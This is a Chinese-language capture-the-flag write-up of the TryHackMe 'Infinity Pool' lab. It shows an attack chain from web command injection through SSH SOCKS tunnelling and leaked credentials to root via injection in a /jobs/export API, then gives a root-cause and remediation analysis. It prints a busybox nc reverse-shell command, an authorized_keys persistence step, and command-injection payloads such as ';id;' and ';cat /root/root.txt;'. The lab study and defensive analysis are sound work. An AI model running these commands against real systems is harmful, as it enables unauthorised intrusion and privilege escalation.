---
title: infinity-pool Writeups
---

# THM — Infinity Pool

> 目标：从外网 Web 入口切入，做内网横向，最终以 `root` 权限读取 `/root/root.txt`。
> 关键链路：**robots.txt → 命令注入（payload 直接上线） → SOCKS 代理 → 端口 3000 配置泄漏 → 端口 9000 详细 health 泄漏 → 端口 8080 拿到 automation key → `/jobs/export` 命令注入 → root**

---

## 0. 攻击链路总览

```
[外网 Web]
   └─ robots.txt 泄露隐藏路由
        └─ 命令注入（无过滤）
             └─ busybox nc ... -e /bin/bash   ← 反向 shell，拿到初始访问
                  └─ 受限 shell 内枚举本地端口 / 上传 SSH key
                       └─ SSH 动态转发（-D 1080）→ SOCKS5 代理
                            ├─ http://127.0.0.1:3000/api/config   → 凭据 + 内部服务地址
                            ├─ http://127.0.0.1:9000/health       → 接口自描述（缺 key）
                            │    └─ ffuf 目录爆破 → /health
                            ├─ http://127.0.0.1:8080/ucp          → automation key
                            └─ POST /jobs/export  (Bearer <key>)
                                 └─ report 字段直接拼进 tar 命令
                                      └─ `; id;`  → 确认 uid=0
                                           └─ `; cat /root/root.txt;` → root flag
```

**信任边界被逐层穿透的三次关键点**

1. 公网 Web 把用户输入交给 shell（初始访问）；
2. 内网服务把“自动化接口描述”和“配置”暴露给任何能连上的人（信息泄漏 → 拿到 key）；
3. 高权限服务（`runs_as: root`）用字符串拼接执行操作系统命令（权限提升 / RCE）。

---

## 1. 初始侦察：robots.txt 泄露隐藏路由

对目标 Web 站点常规访问 `robots.txt`，发现被 `Disallow` 的路径，其中存在一个可执行系统命令的功能页面。

- 该页面**没有任何输入过滤 / 白名单 / 转义**，可直接在参数中注入 shell 命令。

直接构造反弹 shell（目标机自带 busybox）：

```bash
busybox nc <LHOST> <LPORT> -e /bin/bash
```

> 要点：靶机通常没有 `bash -i >& /dev/tcp/...` 所需的条件，但 `busybox nc -e` 几乎一定可用。

---

## 2. 内网探测：受限 shell 下的本地端口枚举

拿到初始立足点后，先看本机在监听什么：

```bash
curl -s http://127.0.0.1:<port>/     # 逐个试探回显
ss -lntp    # 或 netstat -lntp
```

发现**内部 Web 服务**（仅监听 127.0.0.1，外网不可直连）。

### 建立隧道：上传 SSH 公钥 + 动态转发

```bash
# 攻击机
ssh-keygen -t ed25519 -f ./id_infpool

# 目标机（写入 authorized_keys）
mkdir -p ~/.ssh && chmod 700 ~/.ssh
echo '<PUBKEY>' >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys

# 攻击机：起 SOCKS5
ssh -i ./id_infpool -N -D 1080 user@target
```

之后所有对内网的回环地址访问，都通过代理走：

```bash
curl -x socks5://127.0.0.1:1080 http://127.0.0.1:<port>/
```

> 要点：**`-D` 动态转发**比 `-L` 本地端口转发更通用——一个 SOCKS 代理即可访问目标机上任意 `127.0.0.1` 服务，无需为每个端口单独建隧道。

---

## 3. 端口 3000：`/api/config` 敏感配置泄漏

浏览器（挂代理）访问 `http://127.0.0.1:3000/api/config`，接口无鉴权直接返回 JSON：

![](images/cd15978e46bfe1e5ef45ee1ab19eee81b735e975.png)

```json
{
  "automation_endpoint": "http://127.0.0.1:9000",
  "note": "internal network only -- do not expose",
  "ops_note": "UCP still on default template creds (FreePBXUCPTemplateCreator) -- ROTATE.",
  "telephony_pass": "St4yNetlc3d_2026",
  "telephony_portal": "http://127.0.0.1:8080/ucp",
  "telephony_user": "FreePBXUCPTemplateCreator"
}
```

这一处泄漏同时给出了四件事：

- 下一个目标服务的地址与端口（9000 / 8080）；
- 一套**默认模板凭据**（用户名 + 明文口令）；
- 明确的自证式说明：“仅内网，别暴露”。

---

## 4. 端口 9000：健康检查回显过度详细

先直连 `http://127.0.0.1:9000/`，只有 Flask 风格的 404：

![](images/555b6f0777af0f423a7b6699b30ee0a22483b7e7.png)

### ffuf 目录爆破

```bash
ffuf -u http://127.0.0.1:9000/FUZZ \
     -w /usr/share/wordlists/dirb/common.txt \
     -x socks5://127.0.0.1:1080 \
     -mc 200,401,403
```

命中 `http://127.0.0.1:9000/health`：

![](images/fb47d4d24335043e629aae2c5f196a1de90e3182.png)

```bash
curl -s -x socks5://127.0.0.1:1080 http://127.0.0.1:9000/health | jq
```

```json
{
  "endpoints": {
    "GET /health": "service status",
    "POST /jobs/export": {
      "auth": "Authorization: Bearer <automation key>",
      "body": { "report": "<report name>" },
      "desc": "archive the latest data export"
    }
  },
  "runs_as": "root",
  "service": "automation",
  "status": "ok"
}
```

**这一步是整条链的枢纽**：`/health` 把内部 API 的路径、方法、鉴权方式、请求体结构、以及进程运行身份（`root`）全部自曝。攻击者此时只缺一枚 `Authorization` 里的 key。

---

## 5. 端口 8080：从 UCP 页面里捡到 automation key

用第 3 步拿到的默认凭据登录 `http://127.0.0.1:8080/ucp`（FreePBX UCP 风格面板），在记录/日志列表里直接看到 automation key：

![](images/660f2d81c833ec62207b189dfc9d384ec941e442.png)

```
Automation Key: cc_auto_7b3f9a1c4e0d2f6a
（CID 890 → 127.0.0.1:9000）
```

> 要点：**凭据复用**。一个“低价值”的运维面板凭据，换来了最关键的 API 密钥。

---

## 6. `/jobs/export` 接口测试

### 6.1 先确认鉴权是否生效

```bash
curl -X POST -s -x socks5://127.0.0.1:1080 \
  -H "Authorization: Bearer cc_auto_7b3f9a1c4e0d2f6a" \
  -H "Content-Type: application/json" \
  -d '{}' \
  http://127.0.0.1:9000/jobs/export
```

```json
{"error":"field 'report' is required"}
```

![](images/3a66380bf7b0c16182e5a921a105dba6adc5645c.png)

鉴权通过，参数校验存在 → 接口进入下一阶段。

### 6.2 提交正常参数，观察服务端行为

```bash
-d '{"report":"jfo"}'
```

```json
{
  "command": "tar czf /var/automation/exports/jfo.tgz /var/automation/data 2>&1",
  "output": "tar: Removing leading `/` from member names\n"
}
```

![](images/053380edac4a508823b335fa41408368275ed56f.png)

**响应里直接回显了拼接后的完整命令行** —— 说明 `report` 的值被原样塞进 `tar` 命令，没有任何转义或参数化。这就是命令注入的确凿证据。

---

## 7. 命令注入 → root

### 7.1 用 `;` 确认执行身份

```bash
-d '{"report":"jfie;id;"}'
```

```json
{
  "command": "tar czf /var/automation/exports/jfie;id;.tgz /var/automation/data 2>&1",
  "output": "uid=0(root) gid=0(root) groups=0(root)\n..."
}
```

`uid=0` —— 服务以 `root` 运行，注入即拿到最高权限。

### 7.2 读取 root flag

```bash
curl -X POST -s -x socks5://127.0.0.1:1080 \
  -H "Authorization: Bearer cc_auto_7b3f9a1c4e0d2f6a" \
  -H "Content-Type: application/json" \
  -d '{"report":"jfie;cat /root/root.txt;"}' \
  http://127.0.0.1:9000/jobs/export | jq
```

![](images/f788532f1e08115e290c491e9200a82772ad97ba.png)

```json
{
  "command": "tar czf /var/automation/exports/jfie;cat /root/root.txt;.tgz /var/automation/data 2>&1",
  "output": "THM{tr4c3d_t0_th3_h0r1z0n}\n..."
}
```

> Flag 由截图 OCR 还原，个别字符（`0` / `O`、`1` / `l`）可能存在识别歧义，以靶机实际回显为准。

**Flag：`THM{tr4c3d_t0_th3_h0r1z0n}`**

---

## 8. 漏洞本质分析

这条链上没有一个“高危 CVE”，全部是**设计缺陷 + 配置缺陷的叠加**。按严重性从根因说起：

### 8.1 根本原因：危险的“字符串拼接 + shell=True”

```python
# 伪代码，等价于实际行为
cmd = f"tar czf /var/automation/exports/{report}.tgz /var/automation/data 2>&1"
subprocess.run(cmd, shell=True, capture_output=True)
```

- **本质**：把用户可控字符串当作 **shell 语法** 而不是 **数据** 来解释。`;` `|` `&&` `` ` `` `$()` 全部生效。
- **为什么典型**：`shell=True` / `os.system()` / `exec()` 会把一次“拼参数”退化为“执行任意脚本”。
- **正确做法**：`subprocess.run(["tar", "czf", path, src])`（无需 shell），或对 `report` 做严格白名单 `^[A-Za-z0-9_-]{1,64}$` 并与 `exports/` 目录做 `realpath` 前缀校验（防路径穿越）。

### 8.2 权限问题：自动化服务以 root 运行

- `runs_as: root` 说明该进程没有任何降权。一个只做“打包导出”的任务，用 `root` 跑等于把整个系统的完整性押在输入校验上。
- **最小权限**：专用低权用户（如 `automation`）、`NoNewPrivileges`、只读挂载、`/var/automation/exports` 单独可写目录、容器内运行。

### 8.3 信息泄漏：把攻击者需要的东西一次性给全

三层泄漏互相叠加，形成“**自解释型攻击面**”：

| 泄漏点                  | 泄漏内容                                 | 攻击者获得了什么           |
| ----------------------- | ---------------------------------------- | -------------------------- |
| `robots.txt`            | 隐藏路由                                 | 不用爆破就找到命令执行入口 |
| `/api/config`（无鉴权） | 服务地址、默认凭据、明文口令             | 内网拓扑 + 横向入口        |
| `/health`               | 接口清单、鉴权格式、body 结构、`runs_as` | **不用猜就知道怎么打**     |
| UCP 面板记录            | automation key                           | 最后一块拼图               |

- `/health` 这种“调试期自描述接口”被留在生产环境，是本链最致命的放大器：它把一个盲打的 API 变成了**有文档的攻击目标**。
- **本质**：可用性/可观测性接口与安全边界未分离；健康检查应只返回 `{"status":"ok"}`。

### 8.4 凭据管理：默认模板口令 + 明文存储 + 复用

- `ops_note` 自己写着 “still on default template creds — ROTATE”，但没人执行；
- 口令与 API key 以**明文**存在于配置文件 / 面板记录中；
- 低权面板凭据 → 高权 API key，形成**权限跨越**。

### 8.5 架构缺陷：内网即信任（“只监听 127.0.0.1 = 安全”）

- 所有关键服务只绑定 `127.0.0.1`，注释还写着 “internal network only — do not expose”。
- 但**一个 SSRF / 命令注入 / 单点立足点就足以把 loopback 变成可达网络**。绑回环只是降低了“被发现”的概率，不构成访问控制。
- **本质**：把网络位置当成了认证机制。服务之间必须做**服务间认证**（mTLS、短时 token），而不是靠“你连得上所以你是可信的”。



---

## 9. 可复用的方法论

- **进站先看 `robots.txt` / `sitemap.xml` / 注释**，成本极低，常常直接给出攻击面。
- **立足即枚举本地端口**（`ss -lntp`），配合 `ssh -D` 一把梭，别为每个端口建隧道。
- **`/health`、`/debug`、`/api/config`、`/metrics`、`/swagger`、`/openapi.json`** 是内网横向的首选字典项。
- **看到 `{"command": ...}` 这类json回显就别犹豫**：证明注入点存在
- 拼接型注入的**最小验证载荷**：`;id;`、`$(id)`、`` `id` ``、`|id`、`%0aid` —— 哪个能过用哪个。
